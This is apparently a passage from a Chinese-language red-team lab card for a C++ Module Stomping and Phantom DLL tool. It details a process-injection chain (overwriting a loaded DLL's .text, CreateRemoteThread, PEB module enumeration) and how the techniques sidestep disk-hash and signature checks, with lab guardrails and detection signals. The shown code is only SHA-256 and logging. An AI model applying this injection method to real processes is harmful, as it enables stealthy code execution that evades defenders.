# Module Stomping 与 Phantom DLL（R-C2X-24）
语言/运行时：C++17（MSVC x64；仅 Windows SDK） ｜ 平台与架构：Windows 10/11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权隔离靶场、自有测试虚拟机或自有测试进程；本进程模式需自备无害 `<DECOY_DLL>`；跨进程模式需同架构自建测试目标及 `PROCESS_QUERY_INFORMATION`、`PROCESS_VM_READ`、`PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION`、`PROCESS_CREATE_THREAD` 权限，目标非 PPL/受保护进程 ｜ 动作：LoadLibraryW 加载自备 DLL → 解析 PE 头定位 .text 与节范围 → VirtualProtect(PAGE_READWRITE) → 写入自备无害桩 → FlushInstructionCache → VirtualProtect(PAGE_EXECUTE_READ) → CreateThread 或覆盖导出函数触发 → 恢复原字节与保护并 FreeLibrary；跨进程用 NtQueryInformationProcess + PEB Ldr 模块枚举定位基址；Phantom DLL 对照分支先加载→FreeLibrary→改写靶场副本磁盘内容→重新加载同名 DLL ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<DECOY_DLL>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-24 的完整可编译 C++17 单文件实现，源文件保存为 `ModuleStomping.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 头文件与 `kernel32.lib`，`NtQueryInformationProcess` 从 `ntdll.dll` 动态取址。程序读 `<SHELLCODE_FILE>` 的自备无害测试桩与 `<DECOY_DLL>` 的自备无害 DLL，按 `--mode stomp`（默认，Module Stomping）或 `--mode phantom`（Phantom DLL 对照）执行；stomp 模式又分本进程演示与 `--pid <TARGET_PID>` / `target_pid` / `CSKF_TARGET_PID` 启用的跨进程模式。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并；日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节；`<MAX_FRAME>` 属帧协议字段，本卡不使用。`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，配置 JSON 上限 1 MiB，路径上限 260 字符，DLL 文件上限 64 MiB（对齐 D02 `<PAYLOAD_PE>`）。

安全边界与输入约定：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有测试进程上运行，不对系统关键进程（`System`/PID 4、`csrss.exe`、`smss.exe`、`wininit.exe`、`services.exe`、`winlogon.exe`、`lsass.exe`）或第三方/生产进程运行；源码内置进程名与系统目录护栏，拒绝这些目标。
- `<DECOY_DLL>` 必须是自备编译的无害 x64 DLL（例如只导出一个 `int __stdcall dummy(void){ return 0; }` 的测试 DLL，或只用 `ret` 桩的测试 DLL），不得使用 `C:\Windows\System32` 或 `SysWOW64` 下的系统 DLL，也不对第三方软件签名 DLL 投毒。`<SHELLCODE_FILE>` 只放自备无害测试桩，例如 3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`），在隔离机可用 `[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))` 生成。不提交二进制。
- 模式选择：本进程演示（不设 `<TARGET_PID>`）适合核对 PE 节解析、保护切换、哈希差异与异常恢复；跨进程模式（显式设置 `<TARGET_PID>`）适合核对 `OpenProcess`（Sysmon 10）、远程 `LoadLibraryW`（Sysmon 7/8）、`NtQueryInformationProcess` + PEB Ldr 定位、`VirtualProtectEx`/`WriteProcessMemory` 与远程 `CreateRemoteThread`（Sysmon 8）的完整链，要求自建测试进程与本程序同为 AMD64。Phantom DLL 对照分支（`--mode phantom`）只在本进程执行，因为“改写磁盘同名 DLL 再加载”需要先把自备 DLL 复制到靶场工作目录，不能对系统目录或他人文件做写操作。
- 实测门槛：本卡未做实机注入、未采集 Sysmon/EDR 事件，证据状态为「文档核对」；所有事件字段名与缓解策略返回码需在隔离靶场按 D15/D16 核对后回填。跨进程模式在 PPL/受保护进程上必然被拒绝；启用 ACG（`ProcessDynamicCodePolicy`）、HVCI 或 CFG/CET 的进程可能阻止页保护切换、间接调用或使线程异常终止，具体返回码写卡时未实测。

## 调用链关键约定与易错点

调用链：`LoadLibraryW(<DECOY_DLL>) → 从模块基址解析 PE 头与 .text 节范围（VirtualAddress、SizeOfRawData、VirtualSize、SizeOfImage）→ VirtualProtect(页对齐区域, PAGE_READWRITE) → memcpy(shellcode) → FlushInstructionCache → VirtualProtect(PAGE_EXECUTE_READ) → CreateThread 或覆盖导出函数触发 → 恢复原字节与原保护 → FreeLibrary`。跨进程模式在 `LoadLibraryW`（经远程线程调用）之后，用 `NtQueryInformationProcess(ProcessBasicInformation)` 取 PEB，再沿 `PEB.Ldr → PEB_LDR_DATA.InLoadOrderModuleList → LDR_DATA_TABLE_ENTRY` 枚举模块，按 `FullDllName` 匹配定位 `DllBase`，随后把上述本进程 API 换成 `VirtualProtectEx`、`WriteProcessMemory`、`FlushInstructionCache`（传目标进程句柄）与 `CreateRemoteThread`；不用 `GetExitCodeThread` 的返回值当模块基址，因为 `GetExitCodeThread` 只返回 32 位 `DWORD`，x64 下 `HMODULE` 会被截断。

易错点逐项：

1. **节范围与长度**：节在内存中的起点是 `ImageBase + IMAGE_SECTION_HEADER.VirtualAddress`，`SizeOfRawData` 是磁盘对齐后的已初始化字节数，`Misc.VirtualSize` 是加载时实际虚拟长度；可安全改写的长度取 `min(SizeOfRawData, align_up(VirtualSize, SectionAlignment))`，并校验 `VirtualAddress + 节长度 <= SizeOfImage`、`PointerToRawData + SizeOfRawData <= 文件大小`。只按 `SizeOfRawData` 判断会越过未提交页；只按 `VirtualSize` 判断会越过磁盘已初始化数据。
2. **保护切换与页对齐**：`VirtualProtect`/`VirtualProtectEx` 按整页生效，`lpflOldProtect` 只返回区域第一页的旧保护；因此写入区域先按页对齐，并假定 `.text` 各页保护一致（正常链接产物如此）。若 `.text` 旧保护不是可执行权限则拒绝执行，避免把不可执行节误当代码节。写后先 `FlushInstructionCache`，再恢复 `PAGE_EXECUTE_READ`（正常 `.text` 原保护即 `0x20`）；异常路径把原保护值与原字节一起恢复，且恢复字节前需临时重新置为 `PAGE_READWRITE`。
3. **触发点**：默认 `--trigger thread` 用 `CreateThread` 从 `ImageBase + VirtualAddress` 起线程，`lpParameter` 传同一地址（Windows x64 下 `rcx` 与该地址相同，便于位置无关桩）。`--trigger export --export <Name>` 覆盖导出函数入口并由本进程按导出地址调用，适合演示“覆盖导出函数触发”，但 CFG 会对间接调用目标查位图、CET/影子栈会校验返回地址，可能触发 fail-fast，所以默认选线程触发。跨进程导出 RVA 通过读取目标 `IMAGE_EXPORT_DIRECTORY` 的 `AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions` 解析，并拒绝转发导出（函数 RVA 落在导出目录内）。
4. **线程未返回时的清理**：等待超时且 `GetExitCodeThread == STILL_ACTIVE` 时，禁止恢复正在执行的代码页，也禁止 `FreeLibrary` 或释放远程 DLL 路径内存；程序解除清理守卫并退出 2（`E_TIMEOUT`），靶场只能结束自建测试进程或恢复快照。
5. **Phantom DLL 步骤与原理**：(a) 把自备 DLL 复制到靶场工作目录并算原文件 SHA-256；(b) `LoadLibraryW(副本)` 后解析 `.text` 并 `FreeLibrary`，确认 `GetModuleHandleW(副本)` 为空；(c) 在文件解锁状态下改写副本 `.text` 中的目标区域，算新文件 SHA-256；(d) `LoadLibraryW(同一路径)` 重新加载，镜像带着新磁盘内容进入 PEB 模块列表，`MEM_IMAGE` 页内容与当前磁盘文件一致，而与原 DLL 哈希不符；(e) 同样以 `CreateThread` 或导出调用触发并删除副本。易错点是 Windows 映像节对象缓存与残留引用：若 `FreeLibrary` 后仍有句柄或系统复用了同名 section，第二次加载可能拿到旧内容，程序用「内存 `.text` 哈希 == 新磁盘哈希且 != 原 DLL 哈希」校验，不满足就退出 3（`E_VERIFY`）。Phantom DLL 与 Module Stomping 的区别在于：前者先改磁盘再加载、内存页与磁盘一致；后者加载后只改内存页、磁盘文件未变。
6. **CFG/CET/签名校验与哈希不符的检测含义**：Authenticode 签名校验与大部分 EDR 的磁盘哈希基线读的是文件，Module Stomping 不改磁盘，所以签名仍显示有效、Sysmon 7 `ImageLoaded` 的 `Hashes` 仍是原 DLL 哈希；但内存中 `.text` 已被改写，形成「已加载镜像代码页哈希 ≠ 磁盘文件哈希」的差异，这是按模块逐页比对可命中的核心信号。CFG 按位图校验间接调用目标、CET 影子栈校验返回地址、ACG 禁止修改现有可执行代码、HVCI 强制内核态代码完整性策略，这些缓解可能阻断 stomp 或触发异常；不能把“未崩溃”当作“未被检测”。Phantom DLL 改了磁盘副本，因此签名/哈希基线相对原 DLL 漂移，但内存与磁盘一致，单纯内存-磁盘比对不命中，需要结合文件写入（Sysmon 11）与同名 DLL 短时卸载再加载序列。

## 配置、占位符与日志

占位符按 D02 第 2 节与第 6 节四层注入；`<LOG_LEVEL>`、`<CONFIG_FILE>`、`<TARGET_PID>`、`<SHELLCODE_FILE>` 为 D02 已登记项，`<DECOY_DLL>` 为本卡按 D02 命名规则扩展的卡内占位符（需同步 D02 第 2 节与 D18 术语表，写卡时回填）。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32；本卡默认 `0`（表示本进程演示，避免误注入示意 PID 1234）；跨进程须显式提供，拒绝 0、4、当前进程 PID | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 跨进程自建测试进程 PID；仅本进程演示时不设置 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件 |
| `<DECOY_DLL>` | path，默认 `./lab/decoy.dll`；自备 x64 DLL ≤64 MiB，路径 ≤260 字符，禁止系统目录 | `decoy_dll` | `CSKF_DECOY_DLL` | `CSKF_DECOY_DLL_DEFAULT` | `--decoy` | 提供合法模块基址与 `.text` 节的自备 DLL |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置，≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有程序选项（不是 D02 占位符）：`--mode stomp|phantom`（默认 `stomp`）、`--trigger thread|export`（默认 `thread`）、`--export <Name>`（`--trigger export` 时必填）、`--wait-ms 100..600000`（默认 `5000`）、`--lab-dir <Path>`（phantom 副本目录，默认 `./phantom`）、`--keep-decoy`（跨进程模式保留目标中已加载的 DLL）、`--lab-ack`（执行动作前必须显式确认靶场授权，`--selftest` 不需要）、`--selftest`（只校验配置、读取并解析两个文件、输出一条 JSON 日志，不加载 DLL、不打开进程）、`--help`（打印用法退出 0）。这些选项只从命令行读取，不提供环境变量与 JSON 字段。

隔离靶场用的 `cskf.json` 示例（仅本卡字段；`<DECOY_DLL>` 与 `<SHELLCODE_FILE>` 指向自备文件）：

```json
{
  "shellcode_file": "./payload/shellcode.bin",
  "decoy_dll": "./lab/decoy.dll",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供，本程序用 `wmain` 与 `GetEnvironmentVariableW` 读取宽字符路径，仍以 UTF-8 读写配置。
检测/噪声：读取配置本身不产生目标侧改动；配置内容不写入日志，未知字段只记一次计数告警 `config.unknown`，不打印字段值。

优先级示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid`；`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`），`--pid abc` 退出 1（`E_ARG`）。编译宏示例（cmd.exe）：`cl /nologo /EHsc /std:c++17 /utf-8 /DCSKF_DECOY_DLL_DEFAULT=\"C:\\CSKF\\lab\\decoy.dll\" /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" ModuleStomping.cpp kernel32.lib`。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `modstomp`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`（显式配置不存在）、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`decoy.load`、`decoy.parsed`、`selftest.ok`、`fatal`、`load.ok`、`load.fail`、`arch.ok`、`arch.fail`、`ldr.found`、`ldr.miss`、`image.hash.before`、`image.hash.mismatch`、`protect.ok`、`protect.fail`、`write.ok`、`write.fail`、`flush.ok`、`flush.warn`、`thread.created`、`thread.create_fail`、`thread.exited`、`thread.wait`、`cleanup.restored`、`cleanup.skip`、`phantom.copy`、`phantom.unload`、`phantom.reload`、`phantom.verified`、`phantom.cleaned`、`remote.free.ok`。

虚构的 `stderr` 日志示例（时间戳、哈希前缀与地址为示意值，不是实测输出；哈希只记录前 8 位十六进制，不写载荷内容）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"modstomp","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: mode=stomp trigger=thread pid=0 wait_ms=5000 log_level=INFO"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"modstomp","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded: 3 bytes","bytes":3}
{"ts":"2026-12-22T08:00:00.155Z","level":"INFO","component":"modstomp","event":"decoy.parsed","session_id":"","task_id":"","rc":0,"msg":"PE section .text rva=0x1000 usable=0x200 text_sha256=01234567"}
{"ts":"2026-12-22T08:00:00.170Z","level":"INFO","component":"modstomp","event":"image.hash.mismatch","session_id":"","task_id":"","rc":0,"msg":"loaded image code page diverges from disk: mem=89abcdef disk=01234567"}
{"ts":"2026-12-22T08:00:00.180Z","level":"INFO","component":"modstomp","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"thread exited: code=0x0"}
{"ts":"2026-12-22T08:00:00.182Z","level":"INFO","component":"modstomp","event":"cleanup.restored","session_id":"","task_id":"","rc":0,"msg":"original bytes and protection restored"}
```
条件：日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；不含 shellcode 字节与凭据，但 `msg` 含本机测试路径、哈希前缀与退出码，属于本机操作留痕。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 动作完成并已恢复/清理；`--help`；`--selftest` 成功；线程退出码非 0 但清理成功时仍记 `thread.exited` WARN 并退出 0 |
| 1 | `E_ARG` | 未知参数、缺值、`--mode`/`--trigger`/`--log-level` 非法、`--wait-ms` 越界、CLI `--pid` 非十进制或为 0/4/当前进程 PID、路径为空/超 260 字符、目标为系统关键进程、`<DECOY_DLL>` 位于系统目录、未给 `--lab-ack`、`--trigger export` 缺 `--export`、显式 `--config` 不存在或不可读、shellcode 或 DLL 文件不存在（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | 文件读写 I/O 错误、`LoadLibraryW`/`FreeLibrary`/`VirtualAllocEx`/`VirtualProtect(Ex)`/`WriteProcessMemory`/`CreateRemoteThread`/`FlushInstructionCache` 非权限错误、超时后探测线程已退出但清理失败、意外异常；远程加载或执行线程超时且仍在运行归 `E_TIMEOUT`（退出 2） |
| 3 | `E_JSON` | JSON 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层不是对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | `CSKF_TARGET_PID` 非十进制整数；JSON 字段类型不符；位数不匹配；shellcode 为空或超 16 MiB；DLL 超 64 MiB 或非 AMD64 PE；`.text` 未找到或长度不足；加载模块的节信息与磁盘 `<DECOY_DLL>` 不符；Phantom 重载命中缓存、内存哈希与新磁盘哈希不符；导出不存在或为转发导出；`VirtualProtect` 原保护不可执行 |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程）；`IsWow64Process2`、内存或线程 API 返回拒绝访问；shellcode、DLL、配置或靶场副本文件读取/写入被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 ModuleStomping.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `ModuleStomping.exe`，编译产物不提交；仅静态撰写与核对，本次未执行编译或运行）。

## 代码单元

源码按职责分为 14 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `ModuleStomping.cpp`。

### 1. 文件头、编译期默认宏与自包含 SHA-256 实现

本段给出 `ModuleStomping.cpp` 的编译前提、头文件、五个 D02 占位符编译期默认宏及尺寸上限常量，并实现不依赖加密库的自包含 SHA-256（`Sha256` 与 `sha256`）。输入为任意字节缓冲，输出 64 位小写十六进制摘要，供后续「已加载模块代码页哈希 vs 磁盘文件哈希」对照使用；本段只做纯内存计算，不访问进程或文件，无失败分支。

```cpp
// ModuleStomping.cpp 第 1/14 段：文件头、编译期默认宏与自包含 SHA-256 实现
// ModuleStomping.cpp — R-C2X-24：Module Stomping 与 Phantom DLL 对照（C++17，MSVC x64）
// 输入：<SHELLCODE_FILE> 自备无害原始桩（1 B–16 MiB）；<DECOY_DLL> 自备无害 x64 DLL（≤64 MiB）。
// 配置：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期宏（D02 第 3 节）；stderr JSON Lines（D02 第 4 节）；退出码 0–4。
// 三条路径：--mode stomp 本进程 / 显式 --pid 跨进程 / --mode phantom 磁盘副本重载对照。
// 安全边界：仅已授权隔离靶场与自建测试进程；执行动作必须显式传 --lab-ack。
// WIN32_LEAN_AND_MEAN 与 NOMINMAX 收敛 windows.h 体积并禁用 min/max 宏，避免与 std::min/std::max 冲突。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
// 头文件分两组：windows.h/wow64apiset.h 提供 Win32 API、PE 结构与 IsWow64Process2；
// 标准库分别提供定宽整数、控制台输出、memcpy、FILETIME/gmtime_s、宽字符分类、异常、字符串、字节向量与 std::min/max。
#include <windows.h>
#include <wow64apiset.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <exception>
#include <string>
#include <vector>
#include <algorithm>

// 五个默认宏对应 D02 占位符 <SHELLCODE_FILE>、<DECOY_DLL>、<LOG_LEVEL>、<CONFIG_FILE> 与本卡扩展的 <TARGET_PID>；
// TARGET_PID 默认 0 表示本进程演示，防止只编译不传参时误注入示意 PID 1234；显式提供来源由 resolve 的 origin 标记判定。
// 编译期默认宏：本卡把 TARGET_PID 默认设为 0（本进程演示），避免只编译不传参时误注入示意 PID 1234。
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_DECOY_DLL_DEFAULT
#define CSKF_DECOY_DLL_DEFAULT "./lab/decoy.dll"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 0
#endif
// MAX_SC=16 MiB（D02 <SHELLCODE_FILE> 上限）、MAX_DLL=64 MiB（对齐 D02 <PAYLOAD_PE>）、MAX_CFG=1 MiB（JSON 上限）、MAX_PATH_LEN=260 字符（路径上限）。
static constexpr size_t MAX_SC = 16u << 20, MAX_DLL = 64u << 20, MAX_CFG = 1u << 20, MAX_PATH_LEN = 260;

// Sha256：FIPS 180-4 单块压缩状态。h[8] 为初始链变量（前 8 个素数平方根小数部分），b[64] 为当前未压缩缓冲，
// n 为缓冲已存字节数，tot 为累计输入字节数；K[64] 为 64 轮常量。仅用于自检对照，不用于签名验证。
// 自包含 SHA-256：用于「模块代码页哈希 vs 磁盘文件哈希」对照；不依赖 advapi32/bcrypt，不作签名验证。
struct Sha256 {
    uint32_t h[8] = {0x6a09e667u,0xbb67ae85u,0x3c6ef372u,0xa54ff53au,0x510e527fu,0x9b05688cu,0x1f83d9abu,0x5be0cd19u};
    uint8_t b[64] = {}; size_t n = 0; uint64_t tot = 0;
    static const uint32_t K[64];
// r：32 位循环右移 k 位。输入 x 与位数 k（1..31），返回 (x>>k)|(x<<(32-k))；无失败分支，供消息调度与压缩轮函数复用。
    static uint32_t r(uint32_t x, unsigned k) { return (x >> k) | (x << (32 - k)); }
// cmp：压缩单个 64 字节块并就地更新 h[0..7]。输入 p 指向 64 字节；无返回值。
    void cmp(const uint8_t* p) { // 64 字节压缩块
// 先将 16 个大端 32 位字装入 w[0..15]，PE/文件字节序均为小端体系上的显式大端解析。
        uint32_t w[64];
        for (int i = 0; i < 16; ++i) w[i] = (uint32_t(p[4*i])<<24)|(uint32_t(p[4*i+1])<<16)|(uint32_t(p[4*i+2])<<8)|p[4*i+3];
// 再由 σ0/σ1 递推生成 w[16..63]，扩充为 64 个消息字。
        for (int i = 16; i < 64; ++i) {
            uint32_t s0 = r(w[i-15],7)^r(w[i-15],18)^(w[i-15]>>3), s1 = r(w[i-2],17)^r(w[i-2],19)^(w[i-2]>>10);
            w[i] = w[i-16] + s0 + w[i-7] + s1;
        }
// 把 8 个链变量复制到局部 a..z（变量名 c/d/q/z 为避免与成员或宏冲突），随后执行 64 轮主循环。
        uint32_t a=h[0],c=h[1],d=h[2],e=h[3],f=h[4],g=h[5],q=h[6],z=h[7];
// 每轮计算 Σ1(f)、Ch(f,g,q) 与 t1，以及 Σ0(a)、Maj(a,c,d) 与 t2，并整体轮转 a..z。
        for (int i = 0; i < 64; ++i) {
            uint32_t S1=r(f,6)^r(f,11)^r(f,25), ch=(f&g)^(~f&q), t1=z+S1+ch+K[i]+w[i];
            uint32_t S0=r(a,2)^r(a,13)^r(a,22), mj=(a&c)^(a&d)^(c&d), t2=S0+mj;
            z=q; q=g; g=f; f=e+t1; e=d; d=c; c=a; a=t1+t2;
        }
// 把本块结果逐字加回链变量 h[0..7]，形成 SHA-256 压缩函数的反馈状态。
        h[0]+=a; h[1]+=c; h[2]+=d; h[3]+=e; h[4]+=f; h[5]+=g; h[6]+=q; h[7]+=z;
    }
// up：流式追加输入数据。输入任意指针 d 与长度 m，累加 tot 并填充 64 字节块，满块即调用 cmp；无返回值与失败分支。
    void up(const void* d, size_t m) {
        const uint8_t* p = static_cast<const uint8_t*>(d); tot += m;
// 每次取 min(m, 64-n) 字节拷入缓冲剩余空间，避免越界；满 64 字节立即压缩并复位 n。
        while (m) { size_t t = std::min(m, 64 - n); memcpy(b + n, p, t); n += t; p += t; m -= t; if (n == 64) { cmp(b); n = 0; } }
    }
// hex：补最后一次填充并输出 64 位十六进制摘要。加 0x80 终止位，再补 0 至长度 56，最后写 64 位大端总比特数。
    std::string hex() { // 补 0x80 + 0 至长度 56 + 64 位大端比特长度
        uint64_t bits = tot * 8; uint8_t o = 0x80, z = 0; up(&o, 1); while (n != 56) up(&z, 1);
        uint8_t t[8]; for (int i = 0; i < 8; ++i) t[i] = uint8_t(bits >> (56 - 8*i)); up(t, 8);
// 按 h[0..7] 每个字的大端 4 字节顺序查表输出小写十六进制字符，返回 64 字符字符串。
        static const char* D = "0123456789abcdef"; std::string s;
        for (int i = 0; i < 8; ++i) for (int j = 0; j < 4; ++j) { uint8_t v = uint8_t(h[i] >> (24 - 8*j)); s += D[v>>4]; s += D[v&15]; }
        return s;
    }
};
// K[64]：SHA-256 标准 64 个 32 位轮常量（前 64 个素数立方根小数部分），供 cmp 的 t1 使用。
const uint32_t Sha256::K[64] = {
    0x428a2f98u,0x71374491u,0xb5c0fbcfu,0xe9b5dba5u,0x3956c25bu,0x59f111f1u,0x923f82a4u,0xab1c5ed5u,0xd807aa98u,0x12835b01u,0x243185beu,0x550c7dc3u,0x72be5d74u,0x80deb1feu,0x9bdc06a7u,0xc19bf174u,
    0xe49b69c1u,0xefbe4786u,0x0fc19dc6u,0x240ca1ccu,0x2de92c6fu,0x4a7484aau,0x5cb0a9dcu,0x76f988dau,0x983e5152u,0xa831c66du,0xb00327c8u,0xbf597fc7u,0xc6e00bf3u,0xd5a79147u,0x06ca6351u,0x14292967u,
    0x27b70a85u,0x2e1b2138u,0x4d2c6dfcu,0x53380d13u,0x650a7354u,0x766a0abbu,0x81c2c92eu,0x92722c85u,0xa2bfe8a1u,0xa81a664bu,0xc24b8b70u,0xc76c51a3u,0xd192e819u,0xd6990624u,0xf40e3585u,0x106aa070u,
    0x19a4c116u,0x1e376c08u,0x2748774cu,0x34b0bcb5u,0x391c0cb3u,0x4ed8aa4au,0x5b9cca4fu,0x682e6ff3u,0x748f82eeu,0x78a5636fu,0x84c87814u,0x8cc70208u,0x90befffau,0xa4506cebu,0xbef9a3f7u,0xc67178f2u
};
// sha256：一次性计算缓冲区摘要。输入 d 与 n，构造局部 Sha256 并依次调用 up 与 hex；返回 64 字符小写十六进制串，无失败分支。
static std::string sha256(const void* d, size_t n) { Sha256 s; s.up(d, n); return s.hex(); }

```
条件：条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 `cl` 命令行用 `/DCSKF_*_DEFAULT=...` 覆盖默认宏；默认宏仅作隔离靶场占位符，正式运行仍须显式提供路径与 `--lab-ack`。
检测/噪声：检测/噪声：无独立行为，随主流程（配置合并与哈希对照）触发；本段只有编译期声明与内存算法，不产生文件、进程或网络事件。

### 2. 宽字符/UTF-8 转换、JSON Lines 日志与错误码归类

本段实现 `u16u8`/`u8u16` 编码转换、`jesc` JSON 转义、`log_line` 向 `stderr` 输出 D02 第 4 节单行 JSON Lines，以及 `ec`/`wrc`/`wshort`/`log_win`/`log_fail` 统一错误文本与退出码归类。输入为事件名、级别、rc、消息与可选 Win32 错误码；输出为 `stderr` 上的 JSON 对象行，级别低于 `g_lvl` 时直接丢弃，写失败不影响流程。

```cpp
// ModuleStomping.cpp 第 2/14 段：宽字符/UTF-8 转换、JSON Lines 日志与错误码归类
// u16u8：UTF-16 转 UTF-8。输入宽串 w；返回转换后的字节串，空输入或 WideCharToMultiByte 失败返回空串（调用方按配置/路径失败处理）。
// 宽字符/UTF-8 转换与 JSON Lines 日志：msg 单行转义，不输出载荷内容、令牌或凭据。
static std::string u16u8(const std::wstring& w) {
    if (w.empty()) return {};
// 先以 cbMultiByte=0 探测所需缓冲区字节数，n<=0 表示输入非法或转换失败。
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
// 按探测长度分配并二次调用完成转换；不追加 NUL，便于直接拼接 std::string。
    std::string s(size_t(n), '\0'); WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, nullptr, nullptr); return s;
}
// u8u16：UTF-8 转 UTF-16。输入字节串 s，带 MB_ERR_INVALID_CHARS 严格拒绝非法 UTF-8；失败返回空宽串。
static std::wstring u8u16(const std::string& s) {
    if (s.empty()) return {};
// 同样先探测所需 wchar_t 数量，再分配缓冲完成转换；空串或探测失败直接返回空串。
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(size_t(n), L'\0'); MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), &w[0], n); return w;
}
// g_lvl：全局日志过滤阈值（默认 INFO），由 resolve 合并 <LOG_LEVEL> 后更新；lvl_rank 把级别名映射为 0..3，未知名按 1(INFO) 兜底。
static const char* g_lvl = "INFO";
static int lvl_rank(const std::string& s) { return s=="DEBUG"?0 : s=="INFO"?1 : s=="WARN"?2 : s=="ERROR"?3 : 1; }
// jesc：把文本转义为 JSON 字符串内容（不含外层引号）。输入任意字节串，返回转义后的串；
// 按 RFC 8259 转义引号、反斜杠、\n、\r、\t 与其余 <0x20 控制字符，其余字节（含 UTF-8 多字节）原样保留。
static std::string jesc(const std::string& s) {
    std::string o;
    for (unsigned char c : s) {
// 逐字节按无符号字符检查，避免高位字节被当作负整数；控制字符统一写 \u00xx。
        if (c=='"'||c=='\\') { o.push_back('\\'); o.push_back(char(c)); }
        else if (c=='\n') o += "\\n"; else if (c=='\r') o += "\\r"; else if (c=='\t') o += "\\t";
        else if (c < 0x20) { char t[7]; snprintf(t, sizeof(t), "\\u%04x", c); o += t; }
        else o.push_back(char(c));
    }
    return o;
}
// log_line：按 D02 第 4 节输出一行 JSON Lines。输入 level、event、rc、msg 与可选 err/bytes；无返回值。
